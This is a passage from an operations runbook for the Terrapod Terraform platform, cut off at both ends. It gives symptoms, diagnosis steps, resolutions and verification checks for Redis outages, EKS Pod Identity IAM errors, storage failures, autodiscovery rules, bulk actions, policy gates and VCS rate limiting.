   - Network connectivity issues

### Resolution

1. **If Redis pod is down**, restart it or let the StatefulSet controller recover it.

2. **If using ElastiCache Serverless** and seeing `ClusterCrossSlotError`, ensure all pipelines use `transaction=False` (see Redis Cluster Compatibility in CLAUDE.md).

3. **After Redis recovery:**
   - Sessions are lost — users must re-login
   - Listeners will re-register on their next heartbeat (or restart listener pods to force re-join)
   - Scheduler will resume automatically within one interval cycle
   - Live log data in Redis (`tp:log_stream:*`) is lost — check object storage for persisted logs

4. **If Redis is frequently failing**, consider:
   - Increasing Redis memory
   - Enabling persistence (AOF/RDB) for faster recovery
   - Using a managed Redis service with automatic failover

### Verification

- `/health` returns healthy for `redis`
- Users can log in and sessions persist
- Scheduler tasks resume (`terrapod_scheduler_task_executions_total` incrementing)
- Listeners re-appear in pool listings

---

## Plan fails with `sts:TagSession` after switching to EKS Pod Identity

**Symptom.** Runs that assume a further role fail at plan time, and the error
names an action nobody granted or asked for:

```
Error: Cannot assume IAM Role
IAM Role (arn:aws:iam::444455556666:role/automation) cannot be assumed.

Error: operation error STS: AssumeRole, https response error StatusCode: 403,
api error AccessDenied: User:
arn:aws:sts::111122223333:assumed-role/terrapod-runner-prod/eks-my-cluster-...
is not authorized to perform: sts:TagSession
on resource: arn:aws:iam::444455556666:role/automation
```

Two things identify it: the action is **`sts:TagSession`**, not `sts:AssumeRole`,
and the session name begins **`eks-`**, which is Pod Identity's own naming. An
IRSA session does not look like that.

**Cause.** EKS Pod Identity attaches session tags to the pod's credentials and
marks them transitive, so they persist into any role the pod subsequently
assumes — and that chained call needs permission to set them. IRSA attaches no
tags. So policies that were correct under IRSA start failing the moment a
deployment switches, without anything in them changing.

**It will look intermittent.** Accounts whose trust policies already granted
`sts:TagSession` keep working; the rest fail. Expect a subset of workspaces to
break rather than all of them, which is misleading when you are trying to work
out what changed.

**Fix.** Grant `sts:TagSession` alongside `sts:AssumeRole` at **both** ends —
the runner's own policy and the destination role's trust policy. Full detail and
the exact statements: [Role chaining needs `sts:TagSession`](cloud-credentials.md#role-chaining-needs-ststagsession).

Where a trust policy names an account **root** rather than a role, the decision
is delegated to the caller's IAM policy — so the runner-side grant is the one
that matters and a trust-policy-only change will not fix it.

**Check every role your runners can assume**, not just the one that failed. The
failure is generic to every cross-account hop from a Pod Identity runner;
fixing them one at a time as they surface just defers the next.

Nothing in Terrapod changes for this — it is entirely IAM.

## Storage Errors

Object storage (S3, Azure Blob, GCS, or filesystem) failures prevent state uploads, config downloads, log persistence, and cache operations.

### Symptoms

- State version uploads fail
- Runner Jobs fail during artifact download/upload
- `terrapod_storage_errors_total` increasing
- `terrapod_storage_operations_total{status="error"}` increasing

### Diagnosis

1. **Check storage metrics:**
   ```promql
   rate(terrapod_storage_errors_total[5m])
   rate(terrapod_storage_operations_total{status="error"}[5m])
   ```

2. **Check API logs for storage errors:**
   ```logql
   {namespace="<ns>", pod=~"terrapod-api.*"} |= "storage" |= "error"
   ```

3. **Provider-specific checks:**

   **S3:**
   ```bash
   # Check bucket access
   aws s3 ls s3://<bucket>/ --profile <profile>
   # Check IAM role (IRSA)
   kubectl describe sa <terrapod-sa> -n <ns>  # verify eks.amazonaws.com/role-arn annotation
   ```

   **Azure Blob:**
   ```bash
   az storage blob list --container-name <container> --account-name <account> --num-results 1
   # Check workload identity
   kubectl describe sa <terrapod-sa> -n <ns>  # verify azure.workload.identity/client-id annotation
   ```

   **GCS:**
   ```bash
   gsutil ls gs://<bucket>/
   # Check workload identity
   kubectl describe sa <terrapod-sa> -n <ns>  # verify iam.gke.io/gcp-service-account annotation
   ```

   **Filesystem:**
   ```bash
   kubectl exec -it <api-pod> -n <ns> -- ls -la /var/lib/terrapod/storage/
   kubectl exec -it <api-pod> -n <ns> -- df -h /var/lib/terrapod/storage/
   ```

4. **Check presigned URL expiry** — if using IRSA/WIF/WI, the credential lifetime must exceed the presigned URL expiry (default: 3600s).

### Resolution

1. **Permission errors**: Verify the ServiceAccount annotations match the IAM role/managed identity/service account. Restart pods after fixing SA annotations.

2. **Bucket/container not found**: Verify the storage configuration in Helm values matches the actual resource name.

3. **Filesystem full**: Expand the PVC or clean up old artifacts:
   ```bash
   kubectl exec -it <api-pod> -n <ns> -- du -sh /var/lib/terrapod/storage/*
   ```

4. **Network errors**: Check VPC endpoints (S3), private endpoints (Azure), or VPC Service Controls (GCS).

5. **Credential expiry (IRSA/WIF)**: Ensure the ServiceAccount token is being refreshed. Restart pods to force a new token projection.

### Verification

- `terrapod_storage_errors_total` rate drops to zero
- State uploads succeed (create a test state version)
- Runner Jobs can download configs and upload artifacts

---

## Autodiscovery rule didn't fire

**Symptom**: a PR added a directory matching what you thought your autodiscovery rule covers, but no workspace was auto-created.

### Diagnosis

Walk the rule evaluation logic from the outside in:

1. **Is the rule enabled?**
   ```sh
   curl -sk -H "Authorization: Bearer $TOKEN" \
     https://<terrapod>/api/v1/autodiscovery-rules \
     | jq '.data[] | {name: .attributes.name, enabled: .attributes.enabled, repo: .attributes."repo-url"}'
   ```

2. **Did the poller see the PR?** Search the API logs for the rule's repo:
   ```sh
   kubectl logs deploy/terrapod-api --tail=2000 | grep -E "Autodiscovery|<your-repo>"
   ```
   You should see `Autodiscovery created workspace` (success) or `Autodiscovery name collision`/`Autodiscovery: cannot parse repo URL`/`Autodiscovery: failed to list PRs` (each is a clear cause).

3. **Does the rule's pattern actually match the file?** The pattern is matched against the *full path* (e.g. `accounts/alpha/network/main.tf`, not `main.tf`). Test the pattern in a Python REPL with the same engine:
   ```python
   from terrapod.services.workspace_autodiscovery_service import _match_glob
   _match_glob("accounts/alpha/network/main.tf", "accounts/*/**/*.tf")  # True/False
   ```

4. **Is the file actually a terraform file?** Only `*.tf`, `*.tfvars`, `*.tf.json`, `*.tfvars.json`, `*.hcl` trigger autodiscovery. README/CI changes don't.

5. **Is it caught by ignore_patterns?** Same `_match_glob` test against each ignore pattern.

6. **Did the workspace name collide with an existing unrelated workspace?** Search logs for `Autodiscovery name collision`. The collision skip is logged but never errored to the user. Tighten `name-template` to disambiguate (e.g. `name-template: "monorepo-{path}"`).

### Common gotchas

- **GitHub App permissions**: requires `Pull requests: read` (not just `Contents`). If the install was created before commit-status reporting was enabled, the App may lack pull-request scope. Re-grant in GitHub App settings.
- **Default-branch override**: a rule with `branch: ""` resolves to the repo's default branch. If you've renamed the default branch on GitHub but the rule was created before, the rule still tracks the default branch — no action needed. If you set `branch: "main"` literally and renamed to `master`, you need to update the rule.
- **Webhook payloads**: webhook-driven autodiscovery only fires for the repo named in the webhook payload. If you've configured the webhook on a different repo (or org-level webhook with selective filters), autodiscovery may only run on the next 60s poll cycle.

### Verification

After fixing the rule:
- Push a new commit to the test PR (small change to the `.tf` file is enough)
- Within 60s (or sooner via webhook), see the workspace appear in the list
- Workspace's `autodiscovery-rule-id` attribute references the rule

## Autodiscovered workspace stuck in `pending_deletion`

**Symptom**: an autodiscovered workspace shows a `Pending deletion` badge/banner and is not being acted on. This is **by design** — `pending_deletion` is the safe default (`on_directory_delete: flag`) and the terminal action is left to a human.

### Diagnosis

1. Read `lifecycle-reason` on the workspace (API attribute or the detail-page banner). Common reasons:
   - `directory '<dir>' removed on '<branch>'` — the tracked directory was deleted on the branch and the rule did **not** opt in to destroy.
   - `origin PR #<n> closed unmerged; workspace has state — needs an explicit operator action` — a speculative workspace that had already applied state, then its PR was abandoned.
   - `rename <old>-><new> but a workspace already owns <new>; needs an operator decision` — an ambiguous rename collision.
2. Decide intent: is the underlying infrastructure meant to be torn down, or was the directory removal a mistake?

### Resolution

- **Infra should be destroyed**: queue a destroy run on the workspace yourself (it still has its state), let it apply, then delete/archive the workspace. Do **not** flip the rule to `destroy` retroactively expecting it to pick up this workspace — the delete decision already happened; the rule policy is evaluated at branch-advance time.
- **Removal was a mistake**: restore the directory on the branch. The workspace stays as-is (lifecycle reconcile never auto-resurrects); set `lifecycle_state` back to `active` via a direct update once the directory is back, or recreate the workspace.
- Never bulk-destroy `pending_deletion` workspaces blindly — that state exists precisely so a human checks each one.

### Verification

- `lifecycle-state` is `active` (restored) or the workspace is gone (intentionally destroyed + deleted)
- No orphaned state versions remain for a destroyed workspace

## Module autodiscovery rule registered nothing, or too much

Module autodiscovery rules (Admin → Module autodiscovery) register registry modules for the directories they find in a repository. They create registry modules only. They never delete or rename one, and never touch infrastructure. See [Module autodiscovery](registry.md#module-autodiscovery) for how they work.

### How a rule decides what to register

- **Saving a rule registers nothing.** You register modules from its preview, all of them or a picked subset.
- **The first poll records a baseline.** It notes the directories that already exist and registers none of them.
- **Later polls register only new directories:** ones that appear on the tracked branch after the baseline and match the rule. A directory you left unticked in a preview stays unregistered.
- **Changing what a rule matches re-baselines it.** This covers its connection, repository, branch, pattern or ignore paths, and re-enabling a disabled rule. The next poll records a fresh baseline and registers nothing, so widening a rule, or turning one back on after months, never bulk-registers directories you have not previewed. Preview and register them explicitly.

### Diagnosis: nothing registered

1. **Is the rule enabled, and is its VCS connection `active`?** A rule on an inactive connection is skipped, with a warning in the API log.
2. **Has the rule polled yet?** Its first poll only records the baseline. `first-scan-at` on the rule shows when that happened.
3. **Did the tracked branch change?** A rule only walks the repository when the branch head moves.
4. **Does the directory match?** Preview the rule. Only directories holding `.tf` or `.tf.json` files count, and `examples`, `tests`, `fixtures` and hidden directories are always skipped. The ignore patterns apply after the pattern.
5. **Was the candidate skipped?** A preview marks a candidate whose name is taken, or whose provider cannot be derived. A scan reports the reason for each skip. A skipped directory counts as seen, so the rule will not retry it on its own. Fix the name template or provider, then register it from the preview.

### Resolution: too much registered, or the wrong module

- **Remove a module the rule should not have registered** by deleting it in the registry (Registry → Modules). Later polls do not register it again, because the rule has already seen that directory. An explicit scan with no subset would.
- **Stop a rule** by disabling it (Edit → untick Enabled). Deleting a rule leaves its modules registered.
- **Adjust what a rule matches** with its pattern and ignore paths. This re-baselines it, as described above.

### A rule over an org or group

A rule whose `repo-url` names an org, group or pattern (`target-kind` `namespace` or `pattern`) keeps its state per repository. Open **Repositories** on the rule (or `GET …/{id}/repositories`) and read each repository's status and origin.

- **A repository that existed before the rule (`origin` `baseline`) registers nothing until you scan it.** This is by design: only repositories created after the rule's baseline (`origin` `new`) register on their own. Preview the rule and register the ones you want.
- **`covered`**: a single-repository rule on the same connection already names it, so the org rule leaves it alone.
- **`archived`, `empty`, `no-branch`**: not scanned, or nothing to read yet. An empty repository is retried when it changes.
- **`out-of-scope`**: it left the org or no longer matches the pattern. Its modules stay registered; delete them in the registry if they should go.
- **`error`**: read its `last-error`. Failed reads back off and retry.
- **No provider**: a repository without a `terraform-<provider>-<name>` name, on a rule with no `provider`, is skipped as `missing-provider`. That is how application repositories stay out; set `provider`, or narrow `repo-url` to a pattern.
- **The rule's own `last-error`** (a banner in the web UI) says why its last poll could not do all its work. "Skipped" or "paused" means the connection's API quota fell below a floor, and the rule catches up on later cycles. "The listing stopped at N repositories" means the org is larger than `api.config.registry.module_autodiscovery.max_repositories`, and nothing is marked out of scope until a listing completes. A deleted target needs the rule pointed somewhere else.
- **Large orgs are covered over several cycles.** Each cycle lists at most `tree_listings_per_cycle` trees across all org-wide rules, least recently checked first, within `time_budget_seconds`. Raise those if new modules take too long to appear, and watch the connection's API quota.

**"Register all" on an org rule registers every current candidate of every repository**, which can be many modules; the web UI always asks first. If it registered too much, delete the unwanted modules in the registry. Later polls do not bring them back, because the rule has already seen those directories.

**A renamed or transferred repository** is followed by its provider id, and the old path is kept in `previous-paths`, so its modules are not registered a second time. The modules themselves are never edited, so they keep the old `vcs-repo-url`. GitHub and GitLab usually redirect the old URL, so they keep working meanwhile. To repoint one, set its `vcs-repo-url` with the registry module's update (`PATCH`) endpoint.

### Verification

- The rule's preview shows each directory's module as `Already registered as …`, or unregistered, as you intended.
- Registry → Modules lists the modules you expect, and no others from that repository.
- For an org rule, **Repositories** shows each repository in the status you expect, with no unexplained `error`.

## Reverting (or recovering from) a bad bulk-update

**Symptom**: a fleet `POST /api/v1/workspaces/actions/bulk-update` applied an unintended change across many workspaces.

### Diagnosis

1. The bulk-update is **all-or-nothing in a single transaction** and **never triggers runs** — it is a pure settings write. So the blast radius is the settings delta only; no plans/applies were kicked off by the bulk-update itself.
   > **This is the SETTINGS bulk endpoint, not the Workspaces page's selection menu.** The two are different surfaces and their blast radii are opposites: this one writes settings in one transaction and starts nothing, while the selection menu starts runs on each selected workspace and writes no settings. If what you did was tick workspaces on the Workspaces list and choose Plan, Retry, Cancel, Apply or Discard, go to [Recovering from a bulk run action](#recovering-from-a-bulk-run-action-on-selected-workspaces) instead — nothing on this page applies to it. The change lands on each workspace's *next normal run*.
2. `dry_run` defaults to **on**. Confirm whether the offending call actually committed (`dry_run: false`) or was a preview.
3. Identify the exact field(s) changed and the selection filter used (audit log captures the bulk-update call).

### Resolution

- Re-issue the inverse bulk-update with the **same selection filter** and the previous values (settings are reversible — Terrapod keeps versioned state, and no run was triggered, so reverting the setting before the next run is a no-op in infra terms).
- If a normal run already picked up the unintended setting and applied it, treat that like any other unwanted apply: roll the workspace's state version back or apply a corrective change.

### Verification

- Re-query the affected workspaces (server-side workspace search) and confirm the field is restored
- No unexpected runs were created by the revert. The bulk-update still triggers none itself, but it is no longer true that any run you see came from VCS or drift: a bulk-update that turns `auto-configure-enabled` on across a matched set lets the auto-configure cycle create runs of its own thereafter, and those carry `source: auto-configure` rather than arriving from a push or a drift check. Check a surprising run's `source` before attributing it.

## Recovering from a bulk run action on selected workspaces

**Symptom**: workspaces were ticked on the Workspaces list and an action was
chosen from the Selection menu — Plan, Retry run, Cancel run, Apply or Discard
— and the result was not what was intended. Typically an **Apply** across more
workspaces than meant.

**Why it needs its own runbook**: this is the opposite shape to the settings
[bulk-update](#reverting-or-recovering-from-a-bad-bulk-update) above, and the
differences are the whole of the recovery.

| | settings bulk-update | Selection menu |
|---|---|---|
| what it writes | workspace settings | nothing |
| what it starts | nothing | one run action per selected workspace |
| atomicity | one transaction, all-or-nothing | **one request per workspace, sequential, no transaction** |
| a partial result | impossible | **the normal failure mode** |
| dry run | `dry_run` defaults on | **none — the action happens when confirmed** |

Apply and Discard prompt in the irreversible tier, so they confirm on a precise
pointer as well as on touch. Retry does the same when it can apply (on an auto-apply
workspace a retry applies) and on touch only when every selected run is plan-only and not a destroy;
one apply-capable run makes the whole retry ask. Plan and Cancel confirm on touch only. Plan is `plan-only`, so it writes no state
and the worst case is wasted runner capacity.

### Diagnosis

1. **Work out how far it got.** The fan-out is sequential and each refusal is
   reported against its own workspace in the panel, which stays on screen until
   dismissed — read it before navigating away, because it is the only
   per-workspace record the UI keeps. If it is gone, the audit log has one entry
   per call: `POST /api/v1/runs` for Plan, or
   `POST /api/v1/runs/{id}/actions/{apply,discard,cancel,retry}` for the rest.
2. **Separate "refused" from "done".** A workspace with no run to act on is
   refused client-side and never reaches the API; a workspace whose run was in
   the wrong state is refused by the API with its own reason. Neither started
   anything. Only a 2xx did.
3. **For an unintended Apply, find which applies are still in flight.** An apply
   already `applying` is the one case where speed matters — see Resolution.

### Resolution

- **An apply that has not started yet** (the run is `confirmed` but no runner
  Job has claimed it): cancel it, the same way you would cancel any run. The
  Selection menu's own Cancel will do it across the same selection.
- **An apply already in flight**: it is a normal apply, so treat it as one. Do
  **not** reach for the Selection menu's Cancel as a safety net on a
  part-applied fleet — cancelling mid-apply is what leaves state and reality
  disagreeing. Let it finish, then roll the workspace back deliberately with
  [Rollback State Version](api-reference.md#rollback-state-version-terrapod-extension)
  — and read [the 409 after a rollback](#every-applys-state-upload-is-refused-with-409-after-a-rollback)
  first, because a rollback moves the serial, so an apply from a runner that
  planned against the old one is refused. That is the behaviour, not a fault.
- **An unintended Plan**: nothing to undo. The plans supersede on the next real
  run; they cost runner capacity and nothing else.
- **An unintended Discard**: the run is gone and cannot be undiscarded. Queue a
  fresh plan.
- **Partial progress is expected, so re-running the action is safe for the ones
  that were refused** — the refusals are reported per workspace precisely so the
  selection can be narrowed and retried.

### Verification

- The panel reports every workspace as either done or refused-with-a-reason, and
  the count matches the selection.
- `GET /api/v1/workspaces/{id}/runs?page[size]=1` on each affected workspace
  shows the state you expect, and no further runs appear.
- For a rolled-back apply, the workspace's current state version is the one you
  intended and its next plan reports the drift you expect rather than a surprise.

## Cross-workspace `terraform_remote_state` returns 403

**Symptom**: an agent-mode plan errors during init/refresh on a `data "terraform_remote_state"` data source pointing at another Terrapod workspace, with a 403 from `/api/tfe/v2/workspaces/{id}/current-state-version` or `/api/tfe/v2/state-versions/{id}/download`.

**Why**: cross-workspace state reads in agent mode are gated by the **producer's consumer allowlist** — the producer workspace explicitly lists which consumer workspaces may read its (secret-bearing) state. Default is empty. The runner token doesn't satisfy per-user RBAC for another workspace, so without an allowlist entry every cross-workspace read 403s. This is the security design — see [the composition guide](remote-state.md) and the [API reference](api-reference.md#cross-workspace-remote-state-consumers).

### Diagnosis

1. Confirm the consumer is in agent mode — local-mode CLI runs use the user's token and a 403 there means the user lacks `plan` on the producer (label-RBAC), not the allowlist.
2. Identify the producer workspace from the consumer's `terraform_remote_state` config (`workspaces.name`).
3. List the producer's current consumers: `GET /api/v1/workspaces/ws-PRODUCER/remote-state-consumers?filter[remote-state-consumer][type]=outbound`. If the consumer isn't there, that's the cause.

### Resolution

Have the **producer's admin** authorize the consumer — via the Terrapod provider's `terrapod_remote_state_consumer` resource, the API directly, the bulk-update endpoint, or (if the consumer is autodiscovered) the rule's template. The grant is producer-controlled by design: a consumer team cannot self-grant. See the composition guide for the three equivalent paths.

### Verification

- `GET /api/v1/workspaces/ws-PRODUCER/remote-state-consumers?filter[remote-state-consumer][type]=outbound` lists the consumer
- The consumer's next agent-mode plan proceeds past the `data "terraform_remote_state"` data source and resolves the outputs

### Producer deleted or archived

If the producer workspace was deleted, the grant rows cascade-deleted automatically and the consumer's next read returns 404 (no state). If the producer is `archived` via the [autodiscovery lifecycle](autodiscovery.md), the state is retained until purged — reads continue until then. Restoring an archived producer's grant requires recreating the workspace and re-authorizing the consumers.

---

## Runner pods are lingering after failed runs

**Symptom**: finished runner Jobs stay `Active` for up to four hours instead of
being cleaned up, and `kubectl get pods -n <runner-ns>` shows `tprun-*` pods
alive long after their runs should have errored.

Two things follow from that, and the second is the one that gets reported:
those runs still read `planning` or `applying` in the UI and the API rather
than `errored`, and because Terrapod runs at most one apply-capable run per
workspace at a time, **the affected workspaces stop dispatching new runs** —
which presents as a stuck queue rather than as a debugging session left on.

**Why**: per-workspace **debug mode** (`debug-mode: true`) is on for those
workspaces. A failed run's pod is deliberately held open so an operator can
`kubectl exec` into it and reproduce the failure with the run's real
environment — the credentials, DNS and mounts a local reproduction cannot
recreate. The window is `runners.debugLingerSeconds` (default 1800, max 14400).

**This is a credential-exposure window, and it is the reason to check.** While
a pod lingers it still holds the run's auth token and its decrypted
`terraform.tfvars.json` at `/var/run/terrapod/vars`. Anyone with `pods/exec` in
the runner namespace can read both — a wider set than the workspace admins who
can turn debug mode on.

### Diagnosis

```sql
SELECT name FROM workspaces WHERE debug_mode = true;
```

```sh
kubectl get pods -n <runner-ns> -l terrapod.io/run-id --sort-by=.status.startTime
```

### Resolution

- **Per workspace**: set `debug-mode: false` once the investigation is done.
  It is an opt-in for a debugging session, not a standing setting.
- **Deployment-wide**: `runners.debugLingerSeconds: 0` disables the linger
  regardless of any workspace's setting.
- A lingering pod can always be deleted by hand, and that is the normal way to
  finish a debugging session. The phase has already failed, so deleting the pod
  does not change the run's outcome — it only brings it forward: the Job goes
  terminal, and the reconciler errors the run on its next tick instead of at
  the end of the debug window. Until then the run reads as still in progress
  and the workspace's next apply-capable run waits behind it, so delete the pod
  as soon as you have what you came for.

---

## Every apply is held and `blocked-by` says `ai-policy`

**Symptom**: runs across many or all workspaces stop advancing. They sit in
`planning` with a finished plan, `blocked-by: ai-policy`, and the AI panel
shows either a deny verdict or — the confusing case — **no verdict at all**.

**Why**: `ai_summary.policy.enabled` is on with
`enforcement_level: mandatory`, and the gate **fails closed**. Three distinct
states land here, and they need different responses:

| What you see | What happened | Response |
|---|---|---|
| A `failed` verdict with reasons | The model denied against your `deny_criteria`, or the summary's `risk_level` met `risk_threshold` | Read the reasons; fix what they name, or override |
| An `errored` verdict naming the token budget | The fleet-wide `daily_token_budget` is spent, so no verdict could be reached | Raise the budget, wait for rollover, or override |
| An `errored` verdict saying no verdict arrived | The summariser never ruled — its queued work was lost to a restart. The reconciler re-enqueues once, then records this after an hour | Regenerate the plan summary, or override |
| No verdict at all, run held < 1 h | The verdict has not landed yet. A slow model call is normal | Wait; the reconciler re-enqueues at 10 minutes |

**An AI provider outage DOES stop applies when this gate is mandatory.** The
"the summariser is best-effort" note under *AI plan-summary provider outage*
describes the gate-off case only.

### Diagnosis

```sql
-- How many runs are held, and in which state.
SELECT e.outcome, count(*)
FROM runs r LEFT JOIN ai_policy_evaluations e ON e.run_id = r.id
WHERE r.status = 'planning'
GROUP BY e.outcome;   -- a NULL outcome is "held with no verdict"
```

### Resolution

- **Per run**: `POST /api/terrapod/v1/runs/{id}/actions/override-ai-policy`
  (the `run:override` capability). This works even with **no verdict recorded**, and writes
  an explicit no-verdict override rather than forging a pass.
- **Fleet-wide, immediately**: set `api.config.ai_summary.policy.enforcement_level: advisory`
  and roll the API. Verdicts are still recorded; nothing is held.
- **Turn it off**: `api.config.ai_summary.policy.enabled: false`.

A workspace cannot opt out of a **mandatory** gate — `ai_policy_mode: disabled`
only opts out of an advisory one. That asymmetry is deliberate: a fleet-wide
blocking control any workspace admin could switch off is not a control.

---

## Policy enforcement blocking all runs

**Symptom**: after creating or editing an OPA policy set, runs across many (or all) workspaces stop advancing — they sit in `planning` and the run's **Policy Checks** panel shows a mandatory failure.

**Why**: a **mandatory**, broadly-scoped (often `global`) policy set has a policy that denies the plans. A mandatory failure holds the run in `planning` rather than erroring it, so the blast radius is "nothing applies" — recoverable, not destructive. See [policies.md](policies.md).

### Diagnosis

1. Open a blocked run's Policy Checks panel — it names the failing policy set and the specific `deny` messages.
2. Identify the set: `GET /api/v1/policy-sets` — look for `enforcement-level: mandatory` and a broad scope (`global-scope: true` or wide allow-labels).
3. Decide whether the policy is correct-but-the-infra-is-wrong (fix the Terraform), or the policy itself is wrong/too broad.

### Resolution

Pick the least-disruptive option that fits:

- **Policy is wrong** — fix the Rego (`PATCH /api/v1/policies/{id}`) or delete the offending policy. The next reconciler tick re-evaluates held runs automatically.
- **Set is too broadly scoped** — narrow its allow-labels, or set `enabled: false` on the set (`PATCH /api/v1/policy-sets/{id}`) to stop it being evaluated. Disabling does not delete it.
- **Demote to advisory** — `PATCH` the set's `enforcement-level` to `advisory`; runs then proceed with a warning instead of a block. Note the enforcement level is *snapshotted per evaluation*, so already-recorded blocks are cleared by re-evaluation, not by the edit alone — held runs re-evaluate on the next tick.
- **Single urgent run** — a holder of `run:override` (every workspace admin) can override one run with `POST /api/v1/runs/{id}/actions/override-policy` or the `terrapod_policy_check_override` MCP tool. The run page's Policy Checks panel ("Override & Continue") is shown to platform admins only today.
- **Abandon a held run** — discard it (`POST /api/v2/runs/{id}/actions/discard`), or queue a newer run, which supersedes it. Since v1.7.2 a held run stays held until one of these happens; before that it errored with `Job deleted` about ten minutes after its plan finished. Its `blocked-by` attribute says which gate holds it.

### Verification

- `GET /api/v1/runs/{id}/policy-evaluations` for a previously-blocked run shows the mandatory set now `passed` (or `overridden`).
- Held runs advance out of `planning` within one reconciler tick (~10s).

---

## Policy evaluation blocked: runner did not evaluate

**Symptom**: a run is held in `planning` and the Policy Checks panel shows one or more mandatory sets with outcome `errored` and a message starting with **"Runner did not evaluate this mandatory policy set."**

**Why**: OPA evaluation runs on the runner (since #343). For every applicable policy set, the runner is expected to POST a row to `/policy-results` before posting `plan-result`. The post-plan gate compares applicable sets to recorded rows and synthesises an `errored` row for any mandatory set that's missing one — fail-closed.

This usually means **the runner image is from before policy-as-code support / does not know about OPA evaluation**. Common during a Helm rolling upgrade when a node has an older runner image cached and `imagePullPolicy: IfNotPresent` keeps using it until the cache is GC'd. The runbook entry can also fire for a newer runner that posted `plan-result` successfully but failed to POST `/policy-results` for one or more applicable sets — uncommon because the runner entrypoint POSTs policy-results before plan-result and exits non-zero on POST failure (so usually the run is errored by the reconciler, not held at the gate).

### Diagnosis

1. Confirm the runner image. Check the Job pod's image: `kubectl get pods -n terrapod -l app.kubernetes.io/component=runner -o jsonpath='{.items[*].spec.containers[*].image}'`. If you see a SHA / tag from before the Terrapod release that introduced #343, the runner is stale.
2. Check the node's image cache: `kubectl describe pod <tprun-pod>` — the `Containers.runner.Image` and the events around `Pulled` / `Container image already present on machine` tell you whether the node pulled fresh or reused cache.

### Resolution

- **Roll the runner image forward.** Re-deploy with the matching Terrapod version (or restart the affected node so K8s pulls fresh). Future runs on this workspace will then evaluate cleanly.
- **Release this specific run** — a holder of `run:override` can override the synthetic errored evaluation with `POST /api/v1/runs/{id}/actions/override-policy` or the `terrapod_policy_check_override` MCP tool (platform admins also have "Override & Continue" in the Policy Checks panel); the run resumes immediately.

### Verification

- A fresh run on the same workspace shows the policy set with a real outcome (`passed` / `failed`) rather than the synthetic `errored` message.
- The runner pod log includes `Fetching policy bundle...` / `Posting N policy evaluation result(s)` lines — confirms it's a post-#343 image.

---

## VCS poll cycle rate-limited

**Symptom**: a workspace's `vcs-last-error` shows an HTTP 429, or a 403 mentioning a secondary rate limit. Pushes may be picked up a cycle late while it persists.

**Why**: the VCS provider's API allowance for that credential was exhausted. Terrapod already retries 429s and secondary-rate-limit 403s with backoff (honouring `Retry-After`, falling back to `X-RateLimit-Reset`, capped at 60s so a poll-cycle coroutine is never parked for an hour), so short bursts are absorbed without surfacing. One that reaches the workspace means the allowance was still exhausted after those retries — a sizing question rather than a fault.

A poll cycle costs roughly two calls per **distinct** repository + tracked branch (branch head, open PRs/MRs) — deduplicated within the cycle, so a twenty-workspace monorepo costs the same as one workspace. Pushes add an archive download; autodiscovery adds a tree listing.

```
calls per hour = (3600 / poll_interval_seconds) x (distinct repo+branch pairs + sum of ceil(open_prs / 100) over distinct repos)
```

### Diagnosis

1. **Read what Terrapod recorded** — `vcs-last-error` / `vcs-last-error-at` on the workspace (`GET /api/tfe/v2/workspaces/{id}`), or the `vcs_error` health condition in the UI.
2. **Read the connection's saturation verdict** on **Admin → VCS connections** (or `GET /api/v1/vcs-connections`). It reports the consumption rate as a share of the budget and when it runs out. **Read the verdict, not `rate-limit-remaining`**: the budget refills on a fixed window, so the remaining count reads healthy right after a reset however fast it is being spent — that is precisely how a connection consuming twice its budget looks fine for part of every hour. (If you want the provider's own view: GitHub `GET /rate_limit`, GitLab the `RateLimit-Remaining` header. Terrapod's budget reading comes from the same headers, observed on calls it was making anyway.)

   **What is counted.** The consumption rate and the consumer breakdown are Terrapod's own tally of the calls it makes, so they work even where the server reports no budget at all — a self-managed GitLab with rate limiting off still shows you how hard it is being polled. Every REST call Terrapod makes to either provider is counted — poll-cycle lookups, PR/MR reads, repository archive downloads, and the comment and merge writes. Sparse `git` fetches are the exception, and deliberately so: they go over the git transport, which the providers meter separately from the REST allowance the verdict is about. Where the provider reports no budget you get the rate and **no verdict** — there is nothing to classify it against, and a verdict there would be invented.
3. **Expand the breakdown to find the cause.** The top consumers name the repositories, workspaces and modules actually spending, so you can go and fix the one that is misconfigured rather than lengthening every interval. One workspace among hundreds is invisible in a total, which is why this exists.
4. **Count distinct repositories, not workspaces** — the per-cycle deduplication means workspace count is the wrong number to reason with.
5. **Rule out the look-alikes**: a *consistent* 404 on one repository is permission drift (removed from the App installation, narrowed token scope); connect-timeout or TLS errors point at the network path to a self-hosted instance; a GitHub installation token is cached for 50 minutes, so a permission change takes that long to take effect.

### Resolution

The three knobs, in the order worth trying:

- **Lengthen `vcs.module_poll_interval_seconds`** (default 300). It has the most headroom, and both module pollers have webhook accelerators, so lengthening it costs nothing when webhooks are configured.
- **Configure webhooks**, then lengthen `vcs.poll_interval_seconds` too. With webhooks the interval becomes a fallback floor for an undelivered event rather than the wait anyone experiences, which is what makes a longer one comfortable.
- **Give the busy repository its own VCS connection.** Allowances are per credential: a GitHub App's is per *installation*, a GitLab token's per token. Split **by repository**, not by workspace — workspaces sharing a repository already share one deduplicated lookup, so separating them across connections increases total calls. One extra connection carrying everything only moves the ceiling once; if the estate keeps growing, divide **per team** — the `label-totals` in the breakdown show which slice of the connection each team is using, so the split is a number you read rather than a guess.

Full guidance: [VCS integration → Sizing polling for a large estate](vcs-integration.md#sizing-polling-for-a-large-estate).

### Verification

- `vcs-last-error` is null on the affected workspaces after a couple of cycles.
- A push is picked up within the configured interval (or immediately, with webhooks).
- The provider's remaining-allowance header stays clear of zero across a busy hour.

---

## VCS commit status missing after run completion

**Symptom**: a workspace run completes but the corresponding commit status / PR check on GitHub or GitLab stays in `pending` / `running` forever. The Terrapod UI shows the run as `applied` / `errored` / `planned`. The PR check never advances.

**Why**: the dispatcher posting commit statuses (`vcs_status_dispatcher.py`) runs after a triggered task. Per-request retries (3 attempts on 429 / 5xx / transport errors) live in `github_service._github_request` and `gitlab_service._gitlab_request`. When those retries exhaust — typically a multi-minute VCS outage, an expired access token, or a token whose scopes were narrowed — the dispatcher logs an `error`-level line and moves on without re-enqueueing. The run itself is unaffected; only the upstream check display is.

The structured fields on the error log are: `provider`, `target_status`, `workspace_id`, `sha` (first 12 chars), `error`. Alert on:

```
service=terrapod-api logger=terrapod.services.vcs_status_dispatcher
  level=error
  msg="Failed to post VCS commit status (transport retries exhausted)"
```

### Diagnosis

1. **Check the access token validity.** For GitHub App connections, the App's installation token is fetched on-demand and cached for 50 minutes — if the App was uninstalled from the repo the next refresh 404s. For GitLab Project / Group access tokens, the token can expire or have its `read_repository` scope revoked.
